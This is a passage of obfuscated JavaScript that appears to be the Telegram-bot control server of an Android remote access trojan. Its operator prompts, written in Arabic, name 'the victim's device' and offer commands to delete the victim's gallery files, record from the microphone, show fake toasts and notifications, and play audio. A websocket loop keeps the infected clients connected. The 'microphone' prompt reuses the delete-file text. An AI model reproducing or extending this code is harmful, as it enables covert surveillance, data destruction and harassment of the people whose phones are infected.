        force_reply: true
      },
      parse_mode: "HTML"
    });
    currentUuid = _0x3d3438;
  }
  if (_0x5b2662 == "delete_file") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• ادخل مسار الملف الذي تريد \n\n• لاحظ أنه يجب إدخال الوقت عدديًا بوحدات من الثواني ،• لا تحتاج إلى إدخال مسار الملف الكامل ، فقط أدخل المسار الرئيسي. على سبيل المثال، أدخل<b> DCIM/Camera </b> لحذف ملفات المعرض.", {
      reply_markup: {
        force_reply: true
      },
      parse_mode: "HTML"
    });
    currentUuid = _0x3d3438;
  }
  if (_0x5b2662 == "microphone") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• ادخل مسار الملف الذي تريد \n\n• لاحظ أنه يجب إدخال الوقت عدديًا بوحدات من الثواني ،• لا تحتاج إلى إدخال مسار الملف الكامل ، فقط أدخل المسار الرئيسي. على سبيل المثال، أدخل<b> DCIM/Camera </b> لحذف ملفات المعرض.", {
      reply_markup: {
        force_reply: true
      },
      parse_mode: "HTML"
    });
    currentUuid = _0x3d3438;
  }
  if (_0x5b2662 == "toast") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• ادخل الرسالة التي تريد ان تظهر علئ جهاز الضحية\n\n• هي رسالة قصيرة تظهر على شاشة الجهاز لبضع ثوان ،", {
      reply_markup: {
        force_reply: true
      },
      parse_mode: "HTML"
    });
    currentUuid = _0x3d3438;
  }
  if (_0x5b2662 == "show_notification") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• ادخل الرسالة التي تريدها تظهر كما إشعار\n\n• ستظهر رسالتك في شريط حالة الجهاز الهدف مثل الإخطار العادي ،", {
      reply_markup: {
        force_reply: true
      },
      parse_mode: "HTML"
    });
    currentUuid = _0x3d3438;
  }
  if (_0x5b2662 == "play_audio") {
    appBot.deleteMessage(id, _0x13ba10.message_id);
    appBot.sendMessage(id, "°• °• أدخل رابط الصوت الذي تريد تشغيله\n\n• لاحظ أنه يجب عليك إدخال الرابط المباشر للصوت المطلوب ، وإلا فلن يتم تشغيل الصوت ،", {
      reply_markup: {
        force_reply: true
      },
      parse_mode: "HTML"
    });
    currentUuid = _0x3d3438;
  }
});
setInterval(function () {
  appSocket.clients.forEach(function _0xb78a16(_0x341a14) {
    _0x341a14.send("ping");
  });
  try {
    axios.get(address).then(_0x102ce1 => "");
  } catch (_0x4781f3) {}
}, 5000);
appServer.listen(process.env.PORT || 8999);
